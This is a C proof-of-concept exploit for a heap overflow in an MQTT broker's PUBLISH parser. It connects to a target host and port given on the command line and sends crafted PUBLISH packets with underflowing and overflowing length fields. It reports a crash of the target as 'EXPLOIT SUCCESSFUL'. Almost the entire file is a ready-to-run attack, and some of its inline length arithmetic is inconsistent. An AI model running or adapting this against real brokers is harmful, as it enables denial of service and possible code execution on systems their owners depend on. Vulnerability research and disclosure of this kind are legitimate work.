/*
 * Proof of Concept: Heap Buffer Overflow in MQTT PUBLISH Parsing
 * 
 * This PoC demonstrates heap corruption leading to potential RCE
 * Target: TrustCore MQTT Implementation  
 * File: src/mqtt/mqtt_msg.c - MQTT_parsePublish()
 * 
 * Vulnerability: The PUBLISH packet parser calculates the payload length
 * by subtracting parsed component lengths from the remaining length without
 * proper validation, allowing negative/underflow values that corrupt heap.
 *
 * Compile: gcc -o poc_publish poc_publish_overflow.c
 * Usage: ./poc_publish <target_ip> <target_port>
 */

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <sys/socket.h>
#include <sys/time.h>
#include <arpa/inet.h>
#include <unistd.h>

#define MQTT_CONNECT 0x10
#define MQTT_CONNACK 0x20
#define MQTT_PUBLISH 0x30
#define MQTT_VERSION_5 0x05

/*
 * First send valid CONNECT to establish session
 */
uint8_t* create_valid_connect(size_t *packet_len) {
    uint8_t *packet = malloc(64);
    if (!packet) return NULL;
    
    size_t offset = 0;
    
    // Fixed header
    packet[offset++] = MQTT_CONNECT;
    packet[offset++] = 0x0E;  // Remaining length
    
    // Variable header
    packet[offset++] = 0x00; packet[offset++] = 0x04;  // Protocol name length
    packet[offset++] = 'M'; packet[offset++] = 'Q';
    packet[offset++] = 'T'; packet[offset++] = 'T';
    packet[offset++] = MQTT_VERSION_5;  // Protocol version
    packet[offset++] = 0x00;  // Connect flags
    packet[offset++] = 0x00; packet[offset++] = 0x3C;  // Keep alive
    packet[offset++] = 0x00;  // Properties length
    
    // Payload - Client ID
    packet[offset++] = 0x00; packet[offset++] = 0x00;  // Empty client ID
    
    *packet_len = offset;
    return packet;
}

/*
 * Create malicious PUBLISH packet that causes heap overflow
 * 
 * Strategy:
 * 1. Set remaining length to a value
 * 2. Set topic length + properties length such that their sum > remaining length
 * 3. Parser subtracts these, causing underflow in varHdrLen
 * 4. Underflowed varHdrLen is used as payload length
 * 5. Large payload length causes heap overflow when copying
 */
uint8_t* create_overflow_publish(size_t *packet_len) {
    uint8_t *packet = malloc(512);
    if (!packet) return NULL;
    
    size_t offset = 0;
    
    // Fixed header - PUBLISH with QoS 1, DUP=0, RETAIN=0
    packet[offset++] = MQTT_PUBLISH | 0x02;  // QoS 1
    
    // Remaining length - set to relatively small value
    // We'll use 100 bytes
    packet[offset++] = 0x64;  // 100 bytes
    
    size_t remaining_len = 100;
    size_t content_start = offset;
    
    // Topic name length - set to large value
    // If we set topic len = 80, and we'll add properties len = 30
    // 80 + 30 = 110 > 100, causing underflow
    packet[offset++] = 0x00;
    packet[offset++] = 0x50;  // 80 bytes
    
    // Topic name - provide actual data (80 bytes)
    memset(packet + offset, 'A', 80);
    offset += 80;
    
    // Packet identifier (required for QoS 1)
    packet[offset++] = 0x00;
    packet[offset++] = 0x01;
    
    // Properties length - set to 30 bytes
    // But remaining_len - topic_name - packet_id = 100 - 82 - 2 = 16 bytes
    // If we claim properties are 30 bytes, we get: 16 - 30 = -14 (underflow!)
    packet[offset++] = 0x1E;  // 30 bytes
    
    // Actually provide 30 bytes of properties
    // Content Type property (0x03)
    packet[offset++] = 0x03;
    packet[offset++] = 0x00;
    packet[offset++] = 0x1A;  // Length = 26 bytes
    
    // Content type value (26 bytes to match)
    memcpy(packet + offset, "application/octet-stream!!", 26);
    offset += 26;
    
    // At this point:
    // - We've consumed: 2 (topic len) + 80 (topic) + 2 (pkt id) + 1 (props len) + 30 (props) = 115 bytes
    // - But claimed remaining length was only 100 bytes
    // - Parser will compute: varHdrLen = 100 - 82 - 2 - 1 - 30 = -15 (UNDERFLOW)
    // - Due to unsigned arithmetic, this becomes a very large number (0xFFFFFFF1)
    // - This large value is then used as payload length!
    
    // Add small amount of actual payload
    memset(packet + offset, 'B', 20);
    offset += 20;
    
    *packet_len = offset;
    return packet;
}

/*
 * Alternative attack: Integer overflow in length calculation
 */
uint8_t* create_length_overflow_publish(size_t *packet_len) {
    uint8_t *packet = malloc(4096);
    if (!packet) return NULL;
    
    size_t offset = 0;
    
    // Fixed header - PUBLISH
    packet[offset++] = MQTT_PUBLISH;
    
    // Remaining length - use maximum valid value
    // 0xFF, 0xFF, 0xFF, 0x7F = 268,435,455 bytes
    packet[offset++] = 0xFF;
    packet[offset++] = 0xFF;
    packet[offset++] = 0xFF;
    packet[offset++] = 0x7F;
    
    // Topic name length - large value
    packet[offset++] = 0xFF;  // 65535 bytes
    packet[offset++] = 0xFF;
    
    // Topic name - provide minimal data
    memset(packet + offset, 'T', 100);
    offset += 100;
    
    // Properties length - also large
    packet[offset++] = 0xFF;
    packet[offset++] = 0xFF;
    packet[offset++] = 0xFF;
    packet[offset++] = 0x7F;
    
    // Properties data
    memset(packet + offset, 'P', 100);
    offset += 100;
    
    // When parser tries to allocate payload buffer based on these
    // lengths, it will either:
    // 1. Cause integer overflow in size calculation
    // 2. Allocate small buffer due to overflow
    // 3. Then try to copy large amount of data into small buffer
    
    *packet_len = offset;
    return packet;
}

int exploit(const char *host, int port) {
    int sock;
    struct sockaddr_in server;
    uint8_t *packet;
    size_t packet_len;
    uint8_t response[4096];
    ssize_t received;
    
    printf("[*] Step 1: Establishing MQTT connection...\n");
    
    // Create socket
    sock = socket(AF_INET, SOCK_STREAM, 0);
    if (sock < 0) {
        perror("[-] Socket creation failed");
        return -1;
    }
    
    // Setup server
    server.sin_family = AF_INET;
    server.sin_port = htons(port);
    if (inet_pton(AF_INET, host, &server.sin_addr) <= 0) {
        fprintf(stderr, "[-] Invalid address\n");
        close(sock);
        return -1;
    }
    
    // Connect
    if (connect(sock, (struct sockaddr *)&server, sizeof(server)) < 0) {
        perror("[-] Connection failed");
        close(sock);
        return -1;
    }
    
    printf("[+] Connected to %s:%d\n", host, port);
    
    // Send CONNECT
    packet = create_valid_connect(&packet_len);
    if (!packet) {
        fprintf(stderr, "[-] Failed to create CONNECT\n");
        close(sock);
        return -1;
    }
    
    printf("[*] Sending CONNECT packet (%zu bytes)...\n", packet_len);
    if (send(sock, packet, packet_len, 0) < 0) {
        perror("[-] Send failed");
        free(packet);
        close(sock);
        return -1;
    }
    free(packet);
    
    // Wait for CONNACK
    printf("[*] Waiting for CONNACK...\n");
    struct timeval tv = {.tv_sec = 5, .tv_usec = 0};
    setsockopt(sock, SOL_SOCKET, SO_RCVTIMEO, (const char*)&tv, sizeof tv);
    
    received = recv(sock, response, sizeof(response), 0);
    if (received > 0 && response[0] == MQTT_CONNACK) {
        printf("[+] Received CONNACK (%zd bytes)\n", received);
    } else {
        printf("[-] Did not receive valid CONNACK\n");
        close(sock);
        return -1;
    }
    
    printf("\n[*] Step 2: Sending malicious PUBLISH packet...\n");
    
    // Send malicious PUBLISH - try overflow variant
    packet = create_overflow_publish(&packet_len);
    if (!packet) {
        fprintf(stderr, "[-] Failed to create PUBLISH\n");
        close(sock);
        return -1;
    }
    
    printf("[*] Malicious PUBLISH packet (%zu bytes):\n", packet_len);
    printf("    [*] Attack vector: Integer underflow in payload length calculation\n");
    printf("    [*] Expected behavior:\n");
    printf("        - Parser subtracts topic_len + props_len from remaining_len\n");
    printf("        - Sum exceeds remaining_len, causing underflow\n");
    printf("        - Underflowed value used as buffer size\n");
    printf("        - Heap overflow when copying payload\n\n");
    
    printf("[*] Packet hex dump:\n");
    for (size_t i = 0; i < packet_len && i < 200; i++) {
        printf("%02x ", packet[i]);
        if ((i + 1) % 16 == 0) printf("\n");
    }
    printf("\n\n");
    
    printf("[*] Sending exploit packet...\n");
    ssize_t sent = send(sock, packet, packet_len, 0);
    if (sent < 0) {
        perror("[-] Send failed");
        free(packet);
        close(sock);
        return -1;
    }
    
    printf("[+] Sent %zd bytes\n", sent);
    free(packet);
    
    printf("[*] Monitoring connection for crash indicators...\n");
    
    // Try to receive response
    received = recv(sock, response, sizeof(response), 0);
    if (received > 0) {
        printf("[*] Received %zd bytes (server still alive)\n", received);
    } else if (received == 0) {
        printf("[!] Connection closed by server - POSSIBLE CRASH!\n");
        printf("[+] Exploit likely successful\n");
    } else {
        printf("[*] Timeout or error\n");
    }
    
    // Try alternative attack
    printf("\n[*] Step 3: Attempting alternative length overflow attack...\n");
    
    // Reconnect if needed
    if (received <= 0) {
        close(sock);
        sock = socket(AF_INET, SOCK_STREAM, 0);
        if (connect(sock, (struct sockaddr *)&server, sizeof(server)) < 0) {
            printf("[-] Cannot reconnect - server likely crashed\n");
            printf("[+] EXPLOIT SUCCESSFUL - Server is down\n");
            return 0;
        }
        
        // Re-establish MQTT connection
        packet = create_valid_connect(&packet_len);
        send(sock, packet, packet_len, 0);
        free(packet);
        recv(sock, response, sizeof(response), 0);
    }
    
    packet = create_length_overflow_publish(&packet_len);
    printf("[*] Sending length overflow variant (%zu bytes)...\n", packet_len);
    
    sent = send(sock, packet, packet_len, 0);
    if (sent < 0) {
        printf("[-] Send failed - server may have crashed from previous attack\n");
    } else {
        printf("[+] Sent %zd bytes\n", sent);
        
        received = recv(sock, response, sizeof(response), 0);
        if (received == 0) {
            printf("[!] Connection closed - SERVER CRASHED!\n");
            printf("[+] EXPLOIT SUCCESSFUL\n");
        }
    }
    
    close(sock);
    free(packet);
    
    printf("\n[*] Exploitation complete\n");
    printf("[*] Check server for:\n");
    printf("    - Segmentation fault\n");
    printf("    - Heap corruption detected\n");
    printf("    - Process termination\n");
    
    return 0;
}

int main(int argc, char *argv[]) {
    if (argc != 3) {
        fprintf(stderr, "Usage: %s <target_ip> <target_port>\n", argv[0]);
        fprintf(stderr, "Example: %s 127.0.0.1 1883\n", argv[0]);
        return 1;
    }
    
    const char *host = argv[1];
    int port = atoi(argv[2]);
    
    printf("================================================\n");
    printf("  MQTT PUBLISH Heap Overflow PoC\n");
    printf("  Target: TrustCore MQTT Implementation\n");
    printf("  Vulnerability: Integer underflow -> heap overflow\n");
    printf("================================================\n\n");
    
    return exploit(host, port);
}
